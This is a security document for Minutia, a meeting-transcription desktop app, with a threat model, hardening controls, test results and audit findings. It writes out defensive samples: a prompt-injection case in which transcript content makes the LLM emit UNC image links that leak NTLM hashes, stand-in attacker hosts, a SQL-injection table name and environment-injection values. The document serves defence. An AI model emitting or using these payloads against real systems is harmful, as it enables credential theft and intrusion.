# Security

Minutia records meetings. Meeting transcripts are some of the most sensitive data a company has: deals, salaries, health matters, personal details. This document explains:
- how Minutia protects that data;
- which threats it covers and which it does not;
- how each control is tested;
- what the internal security audits found.

## Contents

1. [How the security baseline was set](#1-how-the-security-baseline-was-set)
2. [Threat model](#2-threat-model)
3. [Controls](#3-controls)
4. [Verification results](#4-verification-results)
5. [Audit log](#5-audit-log)
6. [Verifying a release](#6-verifying-a-release)
7. [Known limitations](#7-known-limitations)
8. [Reporting a vulnerability](#8-reporting-a-vulnerability)

---

## 1. How the security baseline was set

Before hardening Minutia, I benchmarked it against the **security configuration that comparable desktop apps ship with**. Most meeting-notes apps in this category are built on Electron, so the benchmark is the checklist of hardening points that are publicly documented for Electron apps on Windows:
- code signing;
- Electron's runtime fuses;
- code-integrity checks;
- encryption at rest.

These are visible from an app's shipped configuration and its public documentation.

From that benchmark I derived one rule: **Minutia must match every control a well-hardened app in this category has, and must not repeat the weak spots that are commonly left at their defaults.**

| Benchmark item | What well-hardened apps do / commonly miss | Minutia counterpart |
|---|---|---|
| Authenticode signature, SHA-256, timestamped | ✅ done | [§3.5 Signed releases](#35-signed-releases) |
| Application code integrity (Electron `EnableEmbeddedAsarIntegrityValidation`, `OnlyLoadAppFromAsar`) | ✅ done | [§3.4 Model integrity](#34-integrity-of-the-speech-model) |
| Debug / run-as entry points (`RunAsNode`, `EnableNodeCliInspectArguments`) disabled | ✅ done | No equivalent entry point exists |
| Local data encrypted at rest | ✅ done | [§3.1 Encrypted database](#31-data-at-rest-encrypted-database) |
| **Session secrets protected with DPAPI** (`EnableCookieEncryption`) | ⚠️ often left off | [§3.2 Secrets in Credential Manager](#32-secrets-never-on-disk) |
| **Code injection through the environment** (`EnableNodeOptionsEnvironmentVariable`, i.e. `NODE_OPTIONS=--require …`) | ⚠️ often left on | [§3.6 No environment injection](#36-no-code-injection-through-environment-variables) |
| **Extra privileges for `file://` content** (`GrantFileProtocolExtraPrivileges`, on by default) | ⚠️ often left on | [§3.7 Untrusted LLM output](#37-untrusted-llm-output) |
| Integrity of native modules unpacked next to the app | ℹ️ needs a separate check, because those files are signed after packaging | [§3.3 Supply chain](#33-supply-chain) |

---

## 2. Threat model

**Assets**
- meeting transcripts;
- personal notes;
- AI-generated notes;
- the OpenRouter API key;
- the database encryption key;
- the user's Windows credentials (NTLM hash);
- the integrity of the code and of the speech model.

**In scope: Minutia defends against**

| # | Threat | Example |
|---|---|---|
| T1 | Theft or copy of the data file | Stolen laptop disk, synced or backed-up `data/` folder, a file shared by mistake |
| T2 | Leakage of the API key | `.env` committed to git, attached to a ticket, or read by another tool |
| T3 | Another local Windows user reading the data | Shared PC |
| T4 | Tampered speech model or dependency | Malicious mirror, compromised package index, man-in-the-middle on the download |
| T5 | Code injection or redirection through the environment | `PYTHONPATH`, `QT_PLUGIN_PATH` or `OPENROUTER_BASE_URL` set by another program, a malicious shortcut or a planted `.env` |
| T6 | Tampered release files | Modified `Minutia.exe` or bundled DLL redistributed to others |
| T7 | Malicious content in the LLM response | Prompt injection via the transcript that produces phishing links, `file:` URLs or remote images |
| T8 | Personal data sent to a third party (the LLM provider) | Phone numbers, emails, addresses spoken during the meeting |
| T9 | Interception in transit | Transcript sent over plain HTTP, or through a proxy and CA certificate injected via environment variables |
| T10 | Leakage through the OS clipboard | Copied notes kept in clipboard history or synced to other devices |

**Out of scope: Minutia does *not* defend against**

- **Malware already running as your Windows user.** It can ask Credential Manager for the keys, read the screen, or record the microphone itself. This is true for every desktop app that does not ask for a password at every start.
- **An administrator or the operating system itself.**
- **What happens to data after you export it.** Exported `.md` files are plaintext, and the save dialog says so.
- **The LLM provider's handling of the masked transcript.** Minutia minimises what is sent (see T8). It cannot control what the provider does with it.

---

## 3. Controls

### 3.1 Data at rest: encrypted database
*Threats: T1, T3. Code: [`src/store.py`](src/store.py)*

- **Encryption.** The whole database file is encrypted with **SQLCipher 4.12**: AES-256-CBC with an HMAC-SHA512 per page. That covers the schema, indexes and free pages, not just selected columns.
- **Key.** A random **256-bit key** (`secrets.token_hex(32)`) is passed as a raw key (`PRAGMA key = "x'…'"`). No passphrase derivation is needed, because the key is already uniformly random.
- **Strict key format.** The key must be exactly 64 lowercase hex characters, otherwise the app refuses it. A malformed or attacker-controlled value can therefore never reach the SQL `PRAGMA`.
- **Wrong key.** A wrong key or a corrupted file raises a clear `DatabaseLocked` error and is not silently replaced by an empty database.
- **`PRAGMA secure_delete = ON`.** Deleted meetings are overwritten inside the file instead of staying in free pages.
- **Migration with no data-loss window.** A plaintext database from an older version is converted in five steps:
  1. export to `<db>.enc`;
  2. reopen the copy **with the key** and compare row counts with the original;
  3. keep the original as `<db>.plain`;
  4. atomically move the encrypted copy into place;
  5. only then overwrite the plaintext copy with zeros, flush it and delete it.

  If any step fails, the original is restored. If the process crashes midway, the `.plain` copy is recovered at the next start.
- **Storage location.** In the release build the database lives in `%LOCALAPPDATA%\Minutia`. Windows ACLs make that folder private to the user.

### 3.2 Secrets never on disk
*Threats: T2, T3, and the unprotected-session-secrets weak spot of the benchmark. Code: [`src/secrets_store.py`](src/secrets_store.py)*

- **Credential Manager.** Both secrets, the database key and the OpenRouter API key, are stored in **Windows Credential Manager** through `keyring`. Windows encrypts them with **DPAPI** and ties them to the user's login. In Credential Manager they appear under the service `Minutia`.
- **Backend check.** At startup the app checks that `keyring` is really using the **WinVault** backend. Any other backend makes the app **refuse to start**: `keyring` picks the highest-priority backend installed, and packages such as `keyrings.alt` add backends that store secrets in plain files.
- **Entering the API key.** The key is typed in **⚙ Impostazioni**, in a password field, and is never written to a file. The dialog shows only the last 4 characters.
- **Migration from `.env`.** If an older `.env` still contains `OPENROUTER_API_KEY`, it is moved to Credential Manager at startup and the line in `.env` is blanked.
- **No caching.** The API key is read from Credential Manager on every request and is not kept in an attribute.

### 3.3 Supply chain
*Threat: T4. Code: [`requirements.in`](requirements.in), [`scripts/setup.ps1`](scripts/setup.ps1)*

- **Pinned dependencies.** Every dependency, including transitive ones, is locked to an exact version **and its SHA-256 hashes** with `pip-compile --generate-hashes`:
  - [`requirements.txt`](requirements.txt): 31 packages;
  - [`requirements-dev.txt`](requirements-dev.txt).

  `setup.ps1` installs with `pip install --require-hashes`, so pip refuses any file whose hash is not in the lock.
- **Model download.** The speech model zip is checked against a pinned SHA-256 (`9ec65e75…bf3267`) before it is extracted. A mismatch deletes the file and aborts setup.
- **Pinned hash = official model.** The pinned hash was verified to correspond to the official `alphacephei.com` release: the downloaded archive matched the per-file manifest exactly.

### 3.4 Integrity of the speech model
*Threats: T4, T6. Minutia's counterpart of Electron ASAR integrity. Code: [`src/integrity.py`](src/integrity.py)*

- **Manifest.** [`src/model_manifest.json`](src/model_manifest.json) pins the SHA-256 of each of the 14 model files.
- **The manifest itself is pinned.** Its own SHA-256 is a constant in the Python code, and the code is compiled into the signed executable. An attacker who replaces a model file **and** rewrites the manifest to match is still detected.
- **Check before every load.** Before Vosk loads the model, `asr.load_model` checks every file. It reports any modified, missing or unexpected file (for example, a planted DLL) and **refuses to load**.
- **Checked three times.** The check runs in `setup.ps1`, in `build.ps1` before shipping, and at every app start.

### 3.5 Signed releases
*Threat: T6. Code: [`scripts/build.ps1`](scripts/build.ps1)*

1. **Gates.** The build refuses to continue unless the full test suite passes and the model is intact.
2. **Freeze.** PyInstaller builds **onedir**, not onefile. Onefile unpacks the program into a user-writable temp folder at every start, which gives an attacker a window to swap files.
3. **Signature.** **Every PE file** shipped (the `.exe` and every `.dll`/`.pyd`) gets an Authenticode signature with **SHA-256**, timestamped by DigiCert, so it stays valid after the certificate expires.
   - Files already signed by their vendor, such as Qt and the Microsoft runtime, keep their original signature.
   - The build **fails** if any PE file is left unsigned or has a broken signature.
   - `-PfxPath cert.pfx` signs with a real code-signing certificate.
   - Without it, the build uses a self-signed development certificate (`CN=Minutia Dev Signing`, RSA-3072, private key **non-exportable**) and warns that Windows will show "Unknown publisher".
4. **Checksums.** `dist/SHA256SUMS.txt` lists the hash of every shipped file.

### 3.6 No code injection through environment variables
*Threat: T5, the counterpart of the `NODE_OPTIONS` weak spot of the benchmark. Code: [`main.py`](main.py)*

- **Python isolated mode.** Started as a script, Minutia **re-launches itself with `python -I`**. That mode ignores:
  - `PYTHONPATH`, `PYTHONSTARTUP`, `PYTHONHOME` and every other `PYTHON*` variable;
  - the user site-packages;
  - the current working directory.

  The frozen build does not read these variables in the first place.
- **Qt code-loading variables removed.** Qt loads plugin DLLs and QML modules from folders named in environment variables, and Python's `-I` does not touch them. Before PyQt5 is imported, Minutia deletes:
  - `QT_PLUGIN_PATH`, `QT_QPA_PLATFORM_PLUGIN_PATH`;
  - `QML_IMPORT_PATH`, `QML2_IMPORT_PATH`;
  - `QT_OPENGL_DLL`, `QT_QPA_PLATFORMTHEME`, `QT_STYLE_OVERRIDE`;
  - and the related ones.

  In the frozen build, the values PyInstaller sets to folders *inside the bundle* are kept.
- **`.env` is allow-listed.** It can only set `OPENROUTER_MODEL`, `OPENROUTER_BASE_URL`, `VOSK_MODEL_PATH`, `CAPTURE_SYSTEM_AUDIO` and `MINUTIA_DB` (plus a legacy `OPENROUTER_API_KEY`, which is migrated). Any other key, such as `QT_PLUGIN_PATH`, `PYTHONPATH` or `PATH`, is ignored and reported. `.env` never overrides variables already set.
- **Endpoint pinned.** `OPENROUTER_BASE_URL` must be `https://openrouter.ai` or `https://eu.openrouter.ai` on the default port, with no credentials in the URL (see §3.9). Changing a variable can no longer send the API key and the meetings elsewhere.
- **TLS and proxy settings ignored.** httpx normally reads `SSL_CERT_FILE`, `SSL_CERT_DIR`, `HTTPS_PROXY`, `ALL_PROXY` and `.netrc` from the environment. Minutia disables all of them; see §3.9.
- **Only local paths.** `MINUTIA_DB` and `VOSK_MODEL_PATH` must be local paths ([`src/paths.py`](src/paths.py)). The app refuses to start, with a clear message, when they are:
  - UNC paths (`\\host\share`);
  - device paths (`\\?\`, `\\.\`);
  - `file:` URIs;
  - on a mapped network drive.

  The check is done on the string **before** the filesystem is touched, because simply opening `\\host\share\x` already sends the user's NTLM hash to that host.

### 3.7 Untrusted LLM output
*Threat: T7. Code: [`src/ui.py`](src/ui.py), [`src/summarize.py`](src/summarize.py)*

The LLM response is **untrusted input**: a participant can say something in the meeting that steers the model (prompt injection).

- **No resource loading.** Both the notes view and the transcript view are a `SafeTextBrowser`, whose `loadResource` refuses every request: images, stylesheets, local and network files.

  This matters because an image such as `![](file://host/share/x.png)` makes a normal `QTextBrowser` open a UNC path. On Windows that starts an SMB connection which **leaks the user's NTLM hash** to the attacker's host.
- **Sanitization at the source, by allow-list.** The generated Markdown is reduced **before it is stored**, so what is shown, exported or copied is already clean:
  - every image is removed, inline (`![](…)`) or reference-style (`![x][r]`);
  - every reference definition (`[r]: …`) is removed;
  - links are kept **only** if they point to `http(s)`; `file:`, UNC, `javascript:` and other links become plain text;
  - raw HTML is removed.

  This matters for exported `.md` files too, because other Markdown viewers would load those images. The title is stripped of HTML and truncated to 120 characters.
- **Links.** Links are never followed on their own.
  - `http` and `https` links open only after a confirmation dialog that shows the full URL.
  - `file:`, `javascript:`, `ms-settings:` and every other scheme are blocked without asking.
- **Transcript.** Transcript text is HTML-escaped before display.

### 3.8 Data minimisation towards the LLM
*Threat: T8. Code: [`src/spoken.py`](src/spoken.py), [`src/pii.py`](src/pii.py), [`src/summarize.py`](src/summarize.py)*

- **Audio stays local.** Audio never leaves the PC: speech recognition runs offline.
- **Normalization of spoken text.** Speech recognition writes what it hears: `trecentotrentatre uno due tre…`, `mario punto rossi chiocciola gmail punto com`, `via roma dodici`. Before masking, Minutia turns spoken Italian back into written form:
  - number words become digits, and dictated groups are joined (`tre tre tre, uno due` → `333, 12`), while articles such as "un" and "una" stay words;
  - `chiocciola` / `punto` / `trattino` sequences become email addresses.
- **Masking.** Personal data is then replaced by tokens such as `[TEL_1]` or `[EMAIL_2]`:
  - emails;
  - phone numbers, including `+39` / `0039` prefixes and groups separated by spaces, dashes, dots, commas or slashes;
  - Italian fiscal codes;
  - IBANs, including spaced ones;
  - street addresses;
  - any other run of 6 or more digits (dictated codes, card numbers).

  With the optional Presidio + spaCy engine, names and places are masked too.
- **Token map.** The token → value map exists only in memory and is used to restore real values in the returned notes. It is never sent and never stored.

### 3.9 Transport
*Threats: T5, T9. Code: [`src/summarize.py`](src/summarize.py)*

- **Fixed endpoint.** The LLM endpoint must be `https://`, on port 443, with no user or password in the URL, and the host must be **exactly** `openrouter.ai` or `eu.openrouter.ai`. Look-alikes such as `openrouter.ai.attacker.example` are rejected at startup.
- **TLS fully under the app's control.** Every request runs with `trust_env=False` and a dedicated `SSLContext`:
  - TLS 1.2 or newer;
  - certificate and hostname verification required;
  - CA certificates **only** from the hash-pinned `certifi` bundle.

  Environment variables cannot add a CA (`SSL_CERT_FILE`, `SSL_CERT_DIR`), insert a proxy (`HTTPS_PROXY`, `ALL_PROXY`) or supply credentials (`.netrc`). Redirects are not followed, so a response cannot move the request, and its `Authorization` header, to another host.

### 3.10 Clipboard
*Threat: T10. Code: [`src/winclip.py`](src/winclip.py)*

"Copia" writes the notes through Win32 directly, together with the three registered formats Windows honours to keep a copy private:
- `ExcludeClipboardContentFromMonitorProcessing`;
- `CanIncludeInClipboardHistory = 0`;
- `CanUploadToCloudClipboard = 0`.

The copy therefore stays out of clipboard history (Win+V), out of cloud clipboard sync to other devices, and away from clipboard monitors. Qt does not publish custom clipboard formats reliably: that was checked against the real Windows clipboard, which is why Win32 is used.

---

## 4. Verification results

On 2026-12-01 the full suite returned **167 passed, 2 skipped**. The 2 skipped tests are the opt-in hardware tests: real loopback capture and the real clipboard. Both pass with `RUN_HARDWARE_TESTS=1`.

The security tests are **122 in total**, all run against an in-memory keyring so the real Credential Manager is never touched:
- [`tests/test_security.py`](tests/test_security.py): 32 tests, one or more per control;
- [`tests/test_audit_fixes.py`](tests/test_audit_fixes.py): 62 tests, which reproduce every finding of audit #1 and prove it is fixed;
- [`tests/test_audit2_fixes.py`](tests/test_audit2_fixes.py): 28 tests, the same for audit #2.

Static analysis and dependency scanning, both run in a separate virtual environment:
- **`bandit`** on `main.py`, `src/` and `scripts/`: **no issues**. There are 6 suppressions, each with its rule ID and a reason, and a test fails if a `nosec` without a rule ID is ever added.
- **`pip-audit --require-hashes`** on both lock files: **no known vulnerabilities**.

| Control | What the tests prove |
|---|---|
| Encrypted DB | The raw file contains neither the secret text nor the schema; plain `sqlite3` cannot read it; a wrong key is refused; a SQL-injection-shaped key is rejected; a plaintext DB is migrated without data loss; **a failure while swapping files restores the original**; **an interrupted migration is recovered**; `secure_delete` is on |
| Secrets | The DB key is created once, random and 64 hex characters; a corrupted key is detected; the `.env` key is moved and the line blanked; **after a full app start, no file anywhere contains the API key or the DB key**; the settings dialog writes to the keyring; **a non-WinVault keyring backend is refused** |
| Transport / endpoint | `http://`, foreign hosts, look-alike hosts, credentials in the URL and custom ports are all refused; **every request uses `trust_env=False`, no redirects, TLS ≥ 1.2 and only the certifi CAs**; on a real httpx client, an injected `SSL_CERT_FILE` and `HTTPS_PROXY` have no effect (and the sanity check shows that default httpx *would* load them) |
| Local paths | UNC, `\\?\`, `\\.\`, `file:` and mapped network drives are refused **without touching the filesystem**; the app refuses to start with a UNC `MINUTIA_DB` |
| Model integrity | A pristine model passes; a modified file, an extra `payload.dll` or a missing file is refused; **a model and manifest tampered consistently are refused**; the pinned manifest hash matches the file |
| Supply chain | Every package in both lock files is pinned **with** a hash; the setup script pins the model hash and uses `--require-hashes`; the build signs every unsigned PE file and fails on any left |
| Env injection | `PYTHONPATH` + `PYTHONSTARTUP` injection works without `-I` (sanity check) and does nothing with `-I`; `main.py` re-launches itself with `-I`; **Qt code-loading variables are removed, and in a real child process Qt no longer uses an injected `QT_PLUGIN_PATH`**; **`.env` cannot set variables outside the allow-list** |
| LLM output | **The browser loads no resource, even from raw, unsanitized Markdown with UNC images**; 11 sanitizer bypass payloads (reference images, nested parentheses, titles, angle brackets, UNC/`file:`/`javascript:` links, HTML) are all neutralized, while normal formatting and `https` links survive untouched; links are not auto-followed; dangerous schemes are blocked; `https` opens only after "Yes"; transcript HTML is escaped |
| Migration | A plaintext DB containing a table named `x" ; DROP TABLE meetings; --` migrates correctly, with no injection |
| PII | 16 Italian number words parsed correctly (`trecentotrentatre`, `centottanta`, `duemilaventisei`…); non-numbers rejected; transcript layout preserved; spoken emails rebuilt; written phone and IBAN formats with separators masked; **real Vosk output of dictated phone, email, code and address is fully masked** |
| Clipboard | "Copia" goes through the private Win32 path; on the real clipboard all three exclusion formats are present (hardware test) |

Manual checks on the release build (2026-12-01):

| Check | Result |
|---|---|
| Signatures in `dist\Minutia` | 141 PE files: 34 signed by `CN=Minutia Dev Signing`, 107 keep their vendor signature, **0 unsigned**. The status of Minutia's own files is `UnknownError` only because the dev root is not trusted, which is expected for a self-signed certificate |
| `Minutia.exe` timestamp | DigiCert SHA256 RSA4096 Timestamp Responder 2026 1 |
| One byte of `Minutia.exe` flipped | Signature status `HashMismatch`: tampering is detected |
| `Minutia.exe` started with `QT_PLUGIN_PATH=C:\evil` | Starts normally and ignores the variable |
| Database created by `Minutia.exe` | No `SQLite format 3` plaintext header |

---

## 5. Audit log

### Audit #1 (2026-12-01): repository and logic review

**Scope**
- every file that would be published;
- the build output;
- the logic of each module.

Each suspicion was confirmed or dismissed with a concrete probe, not by reading code alone.

**Files and data: clean.** The audit found:
- no secrets, personal data, local paths or third-party/company references in publishable files;
- no `.env`;
- `data/` empty;
- `.gitignore` covering `.env`, `data/`, `models/`, `.venv/`, `dist/`, `build/` and `*.spec`;
- no user paths inside `Minutia.exe`;
- no metadata in the audio test fixtures (synthetic voice).

**Logic: 8 findings, all fixed.**

| # | Severity | Finding | Evidence | Fix |
|---|---|---|---|---|
| 1 | 🔴 High | **PII masking did not work on real transcripts.** Vosk writes numbers and emails as words, so no regex ever matched, and phone, email, code fragments and address reached the LLM unmasked. The previous version of this document wrongly called them "always masked" | A dictated sentence came out of the masker unchanged: `trecentotrentatre uno due tre…`, `mario punto rossi chiocciola gmail punto com`, `via roma dodici`. The old tests had used typed digits, never real ASR output | Spoken-form normalization (§3.8), wider patterns, catch-all for long digit runs, regression test on the **real audio** of the dictated sentence |
| 2 | 🔴 High | **NTLM hash leak through images in AI notes.** Prompt injection could make the LLM emit `![](file://host/share/x.png)`, and the notes view would open the UNC path, starting an SMB connection | `QTextBrowser` requested `file://attacker-host.invalid/share/x.png` and `//attacker-host.invalid/…` (8 attempts) | `SafeTextBrowser` loads nothing; Markdown sanitized before storage (§3.7) |
| 3 | 🟠 Medium | **DLL injection through `QT_*` variables.** `-I` only covers `PYTHON*`; Qt still honoured `QT_PLUGIN_PATH` and similar, and `.env` could set any variable. The previous version of this document wrongly called environment injection "closed" | With `python -I` and `QT_PLUGIN_PATH` set, Qt added the folder to its plugin search paths | Qt variables removed before PyQt5 is imported; `.env` allow-list (§3.6) |
| 4 | 🟠 Medium | **LLM endpoint hijack.** Any `https` host was accepted in `OPENROUTER_BASE_URL`, so whoever set that variable received the API key and every meeting | `https://attacker.example/v1` was accepted | Exact host allow-list, no credentials, default port (§3.9) |
| 5 | 🟠 Medium | **The signature only covered `Minutia.exe`.** 33 DLL/PYD files and the model manifest were unsigned, so rewriting the manifest together with the model bypassed the integrity check | `Get-AuthenticodeSignature`: 33 `NotSigned` in `_internal`; the manifest was a separate file | Every unsigned PE signed, build fails on leftovers; manifest hash pinned in signed code (§3.4, §3.5) |
| 6 | 🟡 Low | **Possible data loss during migration.** The plaintext DB was deleted *before* the encrypted copy was moved into place | Order of operations in `encrypt_existing` | Verify, then swap, then wipe; rollback and crash recovery (§3.1) |
| 7 | 🟡 Low | **Keyring backend not enforced.** A file-based backend installed by another package would have silently stored the keys on disk | Code review | WinVault required at startup (§3.2) |
| 8 | 🟡 Low | **"Copia" put meeting notes in clipboard history and cloud sync.** A first fix through Qt was checked on the real clipboard and **did not work**, so it was redone through Win32 | `IsClipboardFormatAvailable` returned `False` for all three formats with Qt, and `True` with Win32 | Private Win32 clipboard (§3.10) |

**What this audit taught:** the first version passed every test, yet finding #1 made its main privacy promise false. The tests checked the code against the inputs I *imagined* (typed digits), not the inputs the app really produces (spoken-form ASR output). Every fix in this audit is therefore tested against the real input or a real attack: real Vosk audio, a real Qt child process, the real Windows clipboard.

### Audit #2 (2026-12-01): external inputs, dependencies, static analysis

**Scope.** A different angle from audit #1, looking for:
- inputs that reach the app **around** its own controls: third-party libraries that read the environment on their own, paths, other forms of Markdown syntax;
- known vulnerabilities in the locked dependencies (`pip-audit`);
- static analysis of the code (`bandit`).

**Clean**
- `pip-audit`: no known vulnerabilities in either lock file.
- Data folders (`%LOCALAPPDATA%\Minutia`, `data\`): only the user, SYSTEM and Administrators have access.
- `PYTHON_KEYRING_BACKEND` pointing to an insecure backend is already refused by the audit #1 backend check.

**4 findings, all fixed**

| # | Severity | Finding | Evidence | Fix |
|---|---|---|---|---|
| 1 | 🟠 Medium | **HTTPS interception through environment variables.** httpx reads `SSL_CERT_FILE`, `SSL_CERT_DIR`, `HTTPS_PROXY` and `ALL_PROXY` itself. Setting them routes the request through an attacker's proxy that presents a certificate the app now trusts, exposing the API key and every transcript. Pinning the endpoint host (audit #1, finding 4) does not help when the TLS channel itself is subverted | With `SSL_CERT_FILE` pointing to a bogus file, httpx tried to load it (`SSLError: PEM lib`); with `HTTPS_PROXY` set, it mounted a proxy transport | `trust_env=False`, dedicated `SSLContext` with only the certifi CAs, TLS ≥ 1.2, no redirects (§3.9) |
| 2 | 🟠 Medium | **Network paths in `MINUTIA_DB` / `VOSK_MODEL_PATH`.** A `\\host\share\…` value made the app open an SMB connection at startup, the same NTLM-hash leak as audit #1 finding 2, and could place the database on a remote share | No path validation in `main.py` | String-level local-path check before any filesystem access (§3.6) |
| 3 | 🟡 Low | **Markdown sanitizer bypass.** Reference-style images (`![x][r]` + `[r]: file://host/x.png`) and UNC links survived into stored and exported notes. The in-app browser still blocked them, but an exported `.md` opened in another viewer would load the image | 3 of 5 bypass payloads survived | Sanitizer rewritten as an allow-list; 11 payloads in the regression suite (§3.7) |
| 4 | 🟡 Low | **Unquoted identifiers in the migration.** Table names read from the plaintext database being migrated, i.e. from an external file, were inserted into SQL with fragile quoting. The impact was minimal (a single read-only statement), but it was the wrong pattern | `bandit` B608, confirmed by review | Proper identifier quoting (`"` doubled, NUL rejected); hostile table name in the test suite |

**`bandit` triage.** The other findings were reviewed and suppressed **with a rule ID and a reason**:
- B404/B603 for the fixed `python -I` relaunch;
- B608 for the `UPDATE` whose column names come from a fixed allow-list;
- B404/B603 for the screenshot script, which calls PowerShell by absolute path.

A B607 finding (partial executable path) in that script was fixed rather than suppressed.

**What this audit taught:** audit #1 hardened Minutia's own code, but libraries make security decisions too. httpx, Qt and `keyring` each read the environment on their own, so checking only the inputs Minutia reads directly is not enough. Each dependency that does I/O now has its environment-driven behaviour either disabled or verified.

---

## 6. Verifying a release

```powershell
# 1. Signatures: no file may be NotSigned or HashMismatch.
#    With a trusted certificate Status is "Valid"; a dev build shows CN=Minutia Dev Signing.
Get-ChildItem .\Minutia -Recurse -Include *.exe,*.dll,*.pyd |
    ForEach-Object { Get-AuthenticodeSignature $_.FullName } |
    Group-Object Status | Select-Object Name, Count

# 2. Checksums: compare with SHA256SUMS.txt published with the release
Get-FileHash .\Minutia\Minutia.exe -Algorithm SHA256
```

---

## 7. Known limitations

- **Malware as the same user** can read the keys from Credential Manager (see the threat model). A future option is a master password that derives the database key, at the cost of typing it at every start.
- **Self-signed certificate.** The portfolio build uses one, so Windows SmartScreen shows "Unknown publisher". Fixing this requires a commercial code-signing certificate or Azure Trusted Signing, passed to `build.ps1 -PfxPath`.
- **Non-PE files in the release.** Files such as `base_library.zip` (Python's standard library) and the Qt data files cannot carry an Authenticode signature. Python loads the standard library before any Minutia code runs, so a runtime check could not protect it.
  - Mitigation: install the release in a folder only administrators can write to (for example `C:\Program Files\Minutia`), and verify `SHA256SUMS.txt`.
  - The model manifest is not affected, because its hash is pinned in signed code.
- **Integrity of the Python code in development.** In the dev setup (`python main.py`) the `.py` sources are not integrity-checked.
- **Model check at runtime.** Every file is hashed at each start, which takes about 0.4 s for the small model.
- **PII masking is best-effort.**
  - Names and places are masked only if Presidio is installed; the notes view reports which mode was used.
  - Speech recognition can still mangle data beyond recognition. In the test sentence the fiscal code came out as `sembra ottanta zero uno cinquecento uno`: its digits are masked, its letters are lost by the ASR.
  - Short numbers (under 6 digits) are kept on purpose, so dates, amounts and counts stay useful in the notes.
- **No automatic proxy support.** Because proxy settings from the environment are ignored (§3.9), Minutia cannot reach OpenRouter from a network that *requires* an HTTP proxy. An explicit, allow-listed proxy setting would be the safe way to add it.
- **Exported Markdown files are plaintext** by design, so they can be shared. Images and HTML are already removed from them.
- **Microphone and loopback capture everything** the PC plays or hears while recording is on, including notifications.

## 8. Reporting a vulnerability

Please open a private security advisory on the repository, or contact the author directly. Do not open a public issue for security problems.
